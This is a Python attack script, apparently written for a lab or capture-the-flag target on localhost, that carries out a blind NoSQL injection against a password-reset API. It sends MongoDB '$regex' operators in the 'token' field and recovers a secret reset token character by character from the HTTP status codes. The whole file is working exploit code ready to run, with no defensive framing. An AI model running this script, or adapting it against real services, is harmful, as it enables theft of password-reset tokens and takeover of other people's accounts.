import re
import json
import requests

URL = "http://localhost:8081/api/password-policy"

# Characters to try. Add any extras you suspect the token may contain
# (e.g. "_", "-", ".", "@", "$") — but remember: every extra char costs
# one more request per position.
CHARACTERS = (
    "abcdefghijklmnopqrstuvwxyz"
    "0123456789"
    "ABCDEFGHIJKLMNOPQRSTUVWXYZ"
    "-_"
)

HEADERS = {
    "User-Agent": "Mozilla/5.0",
    "Accept": "*/*",
    "Content-Type": "application/json",
    "Origin": "http://localhost:8081",
    "Referer": "http://localhost:8081/reset-password?token=what",
}

session = requests.Session()


def prefix_matches(prefix: str) -> bool:
    """
    Return True if some token starts with `prefix`.
    Uses re.escape so that special regex chars in the recovered prefix
    (e.g. '.', '$', '^') don't break the pattern.
    """
    payload = {
        "token": {
            "$regex": f"^{re.escape(prefix)}.*"
        }
    }
    try:
        r = session.post(URL, json=payload, headers=HEADERS, timeout=10)
        return r.status_code == 200
    except requests.RequestException as e:
        print("Request error:", e)
        return False


# ---------------------------------------------------------------
# Recover the token one character at a time
# ---------------------------------------------------------------
token = ""
while True:
    extended = False

    for char in CHARACTERS:
        candidate = token + char
        if prefix_matches(candidate):
            token = candidate
            print(f"[+] Match: {token!r}  (added {char!r})")
            extended = True
            break

    if not extended:
        print(f"\n[!] No character extended the prefix.")
        print(f"[!] Recovered so far: {token!r}")
        print("[!] This is either the full token, or the next char is "
              "not in CHARACTERS (add more chars and rerun).")
        break

print(f"\n[+] Final token: {token!r}")